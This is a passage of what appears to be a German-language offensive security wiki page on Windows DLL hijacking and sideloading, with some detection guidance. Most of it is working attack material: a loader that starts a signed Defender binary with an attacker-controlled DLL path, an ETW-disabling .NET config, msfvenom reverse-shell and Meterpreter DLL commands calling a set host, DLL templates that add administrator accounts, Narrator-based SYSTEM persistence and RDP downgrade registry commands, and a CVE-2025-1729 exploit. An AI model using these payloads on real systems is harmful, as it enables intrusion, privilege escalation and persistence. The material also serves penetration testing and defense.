static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

Beispiel für den praktischen Einsatz
- Legen Sie eine schädliche xmllite.dll (mit den erforderlichen exportierten Funktionen oder als Proxy zur echten DLL) in Ihrem DllPath-Verzeichnis ab.
- Starten Sie eine signierte Binärdatei, von der bekannt ist, dass sie xmllite.dll anhand ihres Namens sucht, und verwenden Sie dazu die obige Technik. Der Loader löst den Import über das angegebene DllPath auf und lädt Ihre DLL seitlich.

Diese Technik wurde in freier Wildbahn beim Einsatz mehrstufiger Sideloading-Ketten beobachtet: Ein erster Starter legt eine Hilfs-DLL ab, die dann eine hijackbare, von Microsoft signierte Binärdatei mit einem benutzerdefinierten DllPath startet, um das Laden der DLL des Angreifers aus einem Bereitstellungsverzeichnis zu erzwingen.<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>Hijacking des .NET-AppDomainManager über `.exe.config`

Bei Zielen mit **.NET Framework** lässt sich Sideloading **vor `Main()`** durchführen, ohne den Speicher zu patchen, indem die benachbarte Datei **`.exe.config`** der Anwendung missbraucht wird. Anstatt sich allein auf die Win32-DLL-Suchreihenfolge zu verlassen, platziert der Angreifer eine legitime .NET-EXE neben einer schädlichen Konfigurationsdatei und einer oder mehreren vom Angreifer kontrollierten Assemblys.

So funktioniert die Kette:<sup>[[15]](#references)[[22]](#references)</sup>
1. Die Host-EXE wird gestartet und die **CLR liest `<exe>.config`**.
2. Die Konfiguration legt **`<appDomainManagerAssembly>`** und **`<appDomainManagerType>`** fest, sodass die Laufzeitumgebung einen vom Angreifer kontrollierten `AppDomainManager` instanziiert.
3. Der bösartige Manager erhält **Ausführung vor `Main()`** innerhalb des vertrauenswürdigen Hostprozesses.
4. Dieselbe Konfiguration kann die CLR dazu zwingen, zuerst lokale Assemblies aufzulösen (zum Beispiel `InitInstall.dll`, `Updater.dll`, `uevmonitor.dll`), und die Laufzeitvalidierung/-telemetrie schwächen, ohne Inline-Patching.

Kampagnenartiges Muster (die genaue Verschachtelung kann je nach Direktive/CLR-Version variieren):

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

Warum das nützlich ist:
- **`<probing privatePath="."/>`** sorgt dafür, dass die Assembly-Auflösung im Anwendungsverzeichnis erfolgt, wodurch der Ordner zu einer vorhersehbaren Sideloading-Angriffsfläche wird.<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** verlagern die Ausführung während der CLR-Initialisierung in den Code des Angreifers, bevor die legitime Anwendungslogik ausgeführt wird.<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`** kann einer Anwendung mit voller Vertrauenswürdigkeit ermöglichen, nicht signierte oder manipulierte Assemblies zu laden, ohne dass die Strong-Name-Validierung fehlschlägt.<sup>[[19]](#references)</sup>
- **`<publisherPolicy apply="no"/>`** verhindert Umleitungen durch Publisher-Richtlinien zu neueren Assemblies.<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** macht die Laufzeitauswahl deterministischer.<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** ist besonders interessant, weil die **CLR ihre eigene ETW-Sichtbarkeit** über die Konfiguration deaktiviert, anstatt dass das Implantat `EtwEventWrite` im Speicher patcht.

In jüngsten Kampagnen beobachtetes operatives Muster:
- Phase 1 legt `setup.exe`, `setup.exe.config` und lokale Assemblies ab.
- Phase 2 kopiert sie in einen glaubwürdig wirkenden **AppData-Update** -Ordner, benennt den Host etwa in `update.exe` um und startet ihn über eine **geplante Aufgabe** erneut.
- Phase 3 überprüft den Ausführungskontext (zum Beispiel, ob der erwartete übergeordnete Prozess `svchost.exe` vom Aufgabenplaner stammt), bevor die finale RAT-DLL/der Export geladen wird.

Ansätze für die Suche:
- Signierte oder anderweitig legitime **.NET-Executable-Dateien** , die mit verdächtigen benachbarten **`.config`** -Dateien an benutzerschreibbaren Speicherorten ausgeführt werden.
- `.config`-Dateien mit **`appDomainManagerAssembly`**, **`appDomainManagerType`**, **`probing privatePath="."`**, **`bypassTrustedAppStrongNames`** oder **`etwEnable enabled="false"`**.
- Geplante Aufgaben, die umbenannte Update-Binärdateien aus **`%LOCALAPPDATA%`** oder anwendungsspezifischen Verzeichnissen wie `\bin\update\` erneut starten.
- Prozessketten, bei denen eine geplante Aufgabe einen vertrauenswürdigen .NET-Host startet, der sofort Assemblies von Drittanbietern aus seinem eigenen Verzeichnis lädt.

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Ausnahmen bei der DLL-Suchreihenfolge laut Windows-Dokumentation

Bestimmte Ausnahmen von der standardmäßigen DLL-Suchreihenfolge sind in der Windows-Dokumentation aufgeführt:

- Wird eine **DLL gefunden, deren Name mit dem einer bereits in den Speicher geladenen DLL übereinstimmt** , überspringt das System die übliche Suche. Stattdessen prüft es zunächst auf Umleitungen und ein Manifest und greift andernfalls auf die bereits im Speicher befindliche DLL zurück. **In diesem Szenario sucht das System nicht nach der DLL**.
- Wird die DLL für die aktuelle Windows-Version als **bekannte DLL** erkannt, verwendet das System die Version dieser bekannten DLL sowie alle von ihr abhängigen DLLs und **verzichtet auf den Suchvorgang**. Der Registrierungsschlüssel **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** enthält eine Liste dieser bekannten DLLs.
- Hat eine **DLL Abhängigkeiten**, werden diese abhängigen DLLs gesucht, als wären sie nur durch ihre **Modulnamen** angegeben – unabhängig davon, ob die ursprüngliche DLL über einen vollständigen Pfad ermittelt wurde.

### <span class="translation-source-anchor" id="escalating-privileges"></span>Berechtigungen erweitern

**Voraussetzungen**:

- Identifizieren Sie einen Prozess, der mit **anderen Berechtigungen** ausgeführt wird oder ausgeführt werden soll (horizontale oder laterale Bewegung) und dem eine **DLL fehlt**.
- Stellen Sie sicher, dass **Schreibzugriff** auf ein beliebiges **Verzeichnis** möglich ist, in dem nach der **DLL** **gesucht wird**. Dies kann das Verzeichnis der ausführbaren Datei oder ein Verzeichnis im Systempfad sein.

Diese Voraussetzungen sind standardmäßig selten erfüllt: Bei privilegierten ausführbaren Dateien fehlen normalerweise keine DLL-Abhängigkeiten, und Standardbenutzer können üblicherweise nicht in Verzeichnisse des System-Suchpfads schreiben. Fehlerhaft konfigurierte Umgebungen können jedoch beide Bedingungen erfüllen.\
Wenn die Voraussetzungen erfüllt sind, sehen Sie sich das Projekt [UACME](https://github.com/hfiref0x/UACME) an. Obwohl das Hauptziel die Umgehung der Benutzerkontensteuerung (UAC) ist, enthält es PoCs für DLL-Hijacking für bestimmte Windows-Versionen, die sich häufig an das von Ihnen gefundene beschreibbare Verzeichnis anpassen lassen.

Beachten Sie, dass Sie Ihre **Berechtigungen in einem Ordner überprüfen** können, indem Sie Folgendes ausführen:<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

Und so können Sie die **Berechtigungen aller Ordner im PATH überprüfen**:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Mit folgendem Befehl können Sie außerdem die Importe einer ausführbaren Datei und die Exporte einer DLL überprüfen:

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

Eine vollständige Anleitung zum **Ausnutzen von DLL-Hijacking zur Erweiterung von Berechtigungen** , wenn Schreibberechtigungen für einen **Ordner im Systempfad** vorliegen, finden Sie hier:


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>Automatisierte Tools

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)prüft, ob Sie Schreibberechtigungen für einen Ordner im System-PATH haben.\
Weitere interessante automatisierte Tools zum Erkennen dieser Schwachstelle sind die **PowerSploit-Funktionen**: _Find-ProcessDLLHijack_, _Find-PathDLLHijack_ und _Write-HijackDll._

### <span class="translation-source-anchor" id="example"></span>Beispiel

Falls Sie ein ausnutzbares Szenario finden, ist es für eine erfolgreiche Ausnutzung besonders wichtig, eine **DLL zu erstellen, die mindestens alle Funktionen exportiert, die die ausführbare Datei aus ihr importiert**. Beachten Sie außerdem, dass DLL-Hijacking nützlich ist, um [die Berechtigungen von „Medium Integrity“ auf „High **(unter Umgehung der UAC)**“ zu erweitern](../../authentication-credentials-uac-and-efs/index.html#uac) oder von[ **„High Integrity“ zu SYSTEM**](../index.html#from-high-integrity-to-system). Ein Beispiel dafür, **wie man eine gültige DLL erstellt**, finden Sie in dieser Studie zum DLL-Hijacking, die sich auf die Ausführung durch DLL-Hijacking konzentriert: [**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows).\
Außerdem finden Sie im **nächsten Abschnitt** einige **grundlegende DLL-Codes** , die als **Vorlagen** oder zum Erstellen einer **DLL mit nicht erforderlichen exportierten Funktionen** nützlich sein können.

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**DLLs erstellen und kompilieren**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**DLL-Proxifizierung**

Im Grunde ist ein **DLL-Proxy** eine DLL, die in der Lage ist, **beim Laden Ihren Schadcode auszuführen** , aber auch die Schnittstelle **bereitzustellen** und wie **vorgesehen** zu **funktionieren** indem sie **alle Aufrufe an die tatsächliche Bibliothek weiterleitet**.

Mit dem Tool [**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) oder [**Spartacus**](https://github.com/Accenture/Spartacus) können Sie tatsächlich **eine ausführbare Datei angeben und die Bibliothek auswählen** , die Sie proxifizieren und eine **proxifizierte DLL erstellen** möchten, oder die **DLL angeben** und eine **proxifizierte DLL erstellen**.

### **Meterpreter**

**Reverse-Shell abrufen (x64):**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Meterpreter abrufen (x86):**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Einen Benutzer erstellen (x86, eine x64-Version habe ich nicht gefunden):**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>Ihre eigene

In vielen Fällen muss die von Ihnen kompilierte DLL **jede vom Zielprozess importierte Funktion exportieren**. Fehlt ein erforderlicher Export, kann die Binärdatei ihn nicht auflösen und der Exploit schlägt fehl.

<details>
<summary>C-DLL-Vorlage (Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>C++-DLL-Beispiel mit Benutzererstellung</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>Alternative C-DLL mit Thread-Einstiegspunkt</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>NativeAOT-DLL mit durch Export ausgelöster Initialisierung

Eine eigenständige **.NET-NativeAOT-Shared-Library** kann als eingeschleuste native DLL verwendet werden, ohne ein explizites `DllMain` zu implementieren. Exportieren Sie statische C#-Methoden mit `[UnmanagedCallersOnly(EntryPoint = "...")]`; wenn der native Host einen dieser vom Compiler generierten Einstiegspunkte aufruft, initialisiert NativeAOT das Modul, und eine `[ModuleInitializer]`-Methode wird vor dem exportierten C#-Methodenkörper ausgeführt. Für die Ausgabe muss keine separate .NET-Laufzeit installiert sein.<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

Die DLL muss weiterhin über die **Exportnamen und ABI-kompatiblen Signaturen** verfügen, die der ausgewählte Host tatsächlich aufruft. Minimale Stubs reichen möglicherweise aus, um die Initialisierung auszulösen. Fehlende Exporte können jedoch das Laden verhindern, und eine falsche Signatur kann den Aufruf beschädigen. Ermitteln Sie die Host-Importe und überprüfen Sie das Ergebnis mit `dumpbin /exports payload.dll`, bevor Sie die Ausgabe in den vom Host erwarteten Abhängigkeitsnamen umbenennen.<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>Minimale NativeAOT-DLL mit Exporten</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

Konfigurieren Sie das Projekt als eigenständige native Windows-D gemeinsam genutzte Bibliothek:<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

Legen Sie die umbenannte DLL neben der kopierten, verwundbaren ausführbaren Datei ab und starten Sie den Host über den Codepfad, der den kompatiblen Export aufruft. Dieser Initialisierungsansatz vermeidet es, komplexe Aufgaben direkt in `DllMain` auszuführen, aber die Voraussetzungen für das Sideloading bleiben unverändert: Der Loader muss die Abhängigkeit anhand ihres Namens auflösen, das Anwendungsverzeichnis auswählen, und sie darf nicht zuvor über KnownDLLs, ein bereits geladenes Modul, eine SxS-Umleitung oder eingeschränkte `LOAD_LIBRARY_SEARCH_*`-Flags erfüllt werden.<sup>[[26]](#references)[[30]](#references)</sup>

Konventionelle native Vorlagen finden Sie unter [Windows-C-Payloads](../windows-c-payloads.md). Eine per Sideloading geladene erste Stufe kann anschließend [Process Hollowing](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe) durchführen; dies ist jedoch eine separate Injektionstechnik und kein Bestandteil der DLL-Auflösung.

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>Erkennung: Laden getarnter DLLs

Elastic Defend 9.5.0 ergänzt ein Ereignis zum Laden einer Bibliothek um `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"`, wenn die geladene Datei nicht von Microsoft signiert ist und ihr Dateiname mit Elastic' zwischengespeichertem Bestand an Windows-/System-DLL-Namen kollidiert. Dadurch werden der Abgleich mit dem Dateinamenbestand sowie die Analyse des Systempfads und der Signatur in den Endpunktsensor verlagert; die zentrale EQL-Abfrage kann daher reduziert werden auf:<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

Betrachten Sie die Anreicherung als wertvollen Ansatzpunkt und nicht als Beweis für sich genommen. Die Zuverlässigkeit steigt, wenn ein signierter Host die DLL aus seinem eigenen **benutzerbeschreibbaren** Verzeichnis lädt, die DLL nicht signiert beziehungsweise nicht vertrauenswürdig ist und `dll.Ext.relative_file_creation_time` zeigt, dass sie kurz vor dem Laden erstellt wurde. Beschränken Sie Ausnahmen auf die genaue Kombination aus Herausgeber, Hostprozess und Installationspfad; unterdrücken Sie einen kollidierenden DLL-Namen nicht global, da legitime Installationsprogramme und Anwendungen private Bibliotheken mit systemähnlichen Namen enthalten können.<sup>[[26]](#references)</sup>

Auf Sensoren ohne diese Anreicherung lässt sich das Verhalten näherungsweise erkennen, indem ein kollidierender DLL-Name mit einem Nicht-System-Ladepfad, einer fehlenden oder nicht vertrauenswürdigen Microsoft-Signatur und einem kurzen Zeitabstand zwischen Dateierstellung und Laden korreliert wird. Dazu ist ein gepflegter Bestand an DLL-Namen sowie eng gefasste Ausnahmen für `%SystemRoot%\\System32`, `SysWOW64`, `WinSxS` und andere genehmigte Bereitstellungspfade erforderlich.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>Fallstudie: Hijacking der Narrator-OneCore-TTS-Lokalisierungs-DLL (Barrierefreiheit/Assistenztechnologien)

Windows Narrator.exe prüft beim Start weiterhin einen vorhersehbaren, sprachspezifischen Lokalisierungs-DLL-Pfad, der für beliebige Codeausführung und Persistenz missbraucht werden kann.<sup>[[7]](#references)</sup>

Wichtige Fakten
- Prüfpfad (aktuelle Builds): `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll` (EN-US).
- Veralteter Pfad (ältere Builds): `%windir%\System32\speech\engine\tts\msttslocenus.dll`.
- Befindet sich am OneCore-Pfad eine beschreibbare, vom Angreifer kontrollierte DLL, wird sie geladen und `DllMain(DLL_PROCESS_ATTACH)` ausgeführt. Exporte sind nicht erforderlich.

Untersuchung mit Procmon
- Filter: `Process Name is Narrator.exe` und `Operation is Load Image` oder `CreateFile`.
- Starten Sie Narrator und beobachten Sie den Ladeversuch des oben genannten Pfads.

Minimale DLL
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

OPSEC: unauffällig bleiben
- Ein einfacher Hijack spricht die Benutzeroberfläche an bzw. hebt sie hervor. Um unauffällig zu bleiben, enumerieren Sie beim Anhängen die Threads von Narrator, öffnen Sie den Hauptthread (`OpenThread(THREAD_SUSPEND_RESUME)`) und `SuspendThread` ihn; fahren Sie in Ihrem eigenen Thread fort. Den vollständigen Code finden Sie im PoC.<sup>[[8]](#references)</sup>

Auslösung und Persistenz über die Barrierefreiheitskonfiguration
- Benutzerkontext (HKCU): `reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/SYSTEM (HKLM): `reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Mit der obigen Konfiguration wird beim Start von Narrator die platzierte DLL geladen. Drücken Sie auf dem sicheren Desktop (Anmeldebildschirm) STRG+WIN+EINGABE, um Narrator zu starten; Ihre DLL wird auf dem sicheren Desktop als SYSTEM ausgeführt.

Durch RDP ausgelöste SYSTEM-Ausführung (laterale Bewegung)
- Klassische RDP-Sicherheitsebene zulassen: `reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- Stellen Sie eine RDP-Verbindung zum Host her und drücken Sie am Anmeldebildschirm STRG+WIN+EINGABE, um Narrator zu starten; Ihre DLL wird auf dem sicheren Desktop als SYSTEM ausgeführt.
- Die Ausführung endet, sobald die RDP-Sitzung geschlossen wird – injizieren Sie schnell oder migrieren Sie den Prozess.

Eigene Barrierefreiheitstools mitbringen (BYOA)
- Sie können einen Registrierungseintrag eines integrierten Barrierefreiheitstools (AT) klonen (z. B. CursorIndicator), ihn so bearbeiten, dass er auf eine beliebige Binärdatei/DLL verweist, und ihn importieren. Legen Sie anschließend `configuration` auf den Namen dieses AT fest. Dadurch wird die Ausführung beliebigen Codes über das Barrierefreiheitsframework ermöglicht.

Hinweise
- Zum Schreiben in `%windir%\System32` und Ändern von HKLM-Werten sind Administratorrechte erforderlich.
- Die gesamte Payload-Logik kann in `DLL_PROCESS_ATTACH` untergebracht werden; Exporte sind nicht erforderlich.

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>Fallstudie: CVE-2025-1729 – Rechteausweitung mithilfe von TPQMAssistant.exe

Dieser Fall veranschaulicht **Phantom-DLL-Hijacking** im Lenovo TrackPoint Quick Menu (`TPQMAssistant.exe`), erfasst unter **CVE-2025-1729**.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>Details zur Sicherheitslücke

- **Komponente**: `TPQMAssistant.exe` im Verzeichnis `C:\ProgramData\Lenovo\TPQM\Assistant\`.
- **Geplante Aufgabe**: `Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask` wird täglich um 9:30 Uhr im Kontext des angemeldeten Benutzers ausgeführt.
- **Verzeichnisberechtigungen**: Für `CREATOR OWNER` beschreibbar, sodass lokale Benutzer beliebige Dateien ablegen können.
- **DLL-Suchverhalten**: Versucht zuerst, `hostfxr.dll` aus dem Arbeitsverzeichnis zu laden, und protokolliert bei Fehlen „NAME NOT FOUND“. Dies weist darauf hin, dass das lokale Verzeichnis bei der Suche Vorrang hat.

### <span class="translation-source-anchor" id="exploit-implementation"></span>Implementierung des Exploits

Ein Angreifer kann ein schädliches `hostfxr.dll`-Stub im selben Verzeichnis ablegen und so die fehlende DLL ausnutzen, um Code im Kontext des Benutzers auszuführen:

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>Angriffsablauf

1. Legen Sie als Standardbenutzer `hostfxr.dll` in `C:\ProgramData\Lenovo\TPQM\Assistant\` ab.
2. Warten Sie, bis die geplante Aufgabe um 9:30 Uhr im Kontext des aktuellen Benutzers ausgeführt wird.
3. Wenn bei der Ausführung der Aufgabe ein Administrator angemeldet ist, wird die schädliche DLL in der Sitzung des Administrators mit mittlerer Integrität ausgeführt.
4. Kombinieren Sie gängige Techniken zur Umgehung der Benutzerkontensteuerung, um von mittlerer Integrität zu SYSTEM-Berechtigungen zu wechseln.

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>Fallstudie: MSI-CustomAction-Dropper + DLL-Side-Loading über einen signierten Host (wsc_proxy.exe)

Bedrohungsakteure kombinieren häufig MSI-basierte Dropper mit DLL-Side-Loading, um Nutzlasten in einem vertrauenswürdigen, signierten Prozess auszuführen.<sup>[[10]](#references)</sup>

Übersicht der Angriffskette
- Der Benutzer lädt eine MSI-Datei herunter. Während der GUI-Installation wird unbemerkt eine CustomAction ausgeführt (z. B. LaunchApplication oder eine VBScript-Aktion), die die nächste Stufe aus eingebetteten Ressourcen rekonstruiert.
- Der Dropper schreibt eine legitime, signierte EXE-Datei und eine schädliche DLL in dasselbe Verzeichnis (Beispielpaar: von Avast signierte wsc_proxy.exe + vom Angreifer kontrollierte wsc.dll).
- Beim Start der signierten EXE lädt die Windows-DLL-Suchreihenfolge zuerst wsc.dll aus dem Arbeitsverzeichnis und führt so Angreifercode unter einem signierten übergeordneten Prozess aus (ATT&CK T1574.001).

MSI-Analyse (worauf Sie achten sollten)
- Tabelle CustomAction:
  - Achten Sie auf Einträge, die ausführbare Dateien oder VBScript ausführen. Verdächtiges Beispielmuster: LaunchApplication, das eine eingebettete Datei im Hintergrund ausführt.
  - Untersuchen Sie in Orca (Microsoft Orca.exe) die Tabellen CustomAction, InstallExecuteSequence und Binary.
- Eingebettete/aufgeteilte Nutzlasten in der MSI-CAB-Datei:
  - Administrative Extraktion: msiexec /a package.msi /qb TARGETDIR=C:\out
  - Oder verwenden Sie lessmsi: lessmsi x package.msi C:\out
  - Achten Sie auf mehrere kleine Fragmente, die von einer VBScript-CustomAction zusammengesetzt und entschlüsselt werden. Typischer Ablauf:

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

Praktisches Side-Loading mit wsc_proxy.exe
- Legen Sie diese beiden Dateien im selben Ordner ab:
  - wsc_proxy.exe: legitimer, signierter Host (Avast). Der Prozess versucht, wsc.dll anhand ihres Namens aus seinem Verzeichnis zu laden.
  - wsc.dll: Angreifer-DLL. Wenn keine bestimmten Exporte erforderlich sind, genügt DllMain; andernfalls erstellen Sie eine Proxy-DLL und leiten erforderliche Exporte an die echte Bibliothek weiter, während die Nutzlast in DllMain ausgeführt wird.
- Erstellen Sie eine minimale DLL-Nutzlast:

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- Für erforderliche Exporte verwenden Sie ein Proxy-Framework (z. B. DLLirant/Spartacus), um eine weiterleitende DLL zu erstellen, die auch Ihre Nutzlast ausführt.

- Diese Technik beruht auf der DLL-Namensauflösung durch die Host-Binärdatei. Verwendet der Host absolute Pfade oder sichere Ladeflags (z. B. LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories), schlägt das Hijacking möglicherweise fehl.
- KnownDLLs, SxS und weitergeleitete Exporte können die Priorität beeinflussen und müssen bei der Auswahl der Host-Binärdatei und des Exportsatzes berücksichtigt werden.

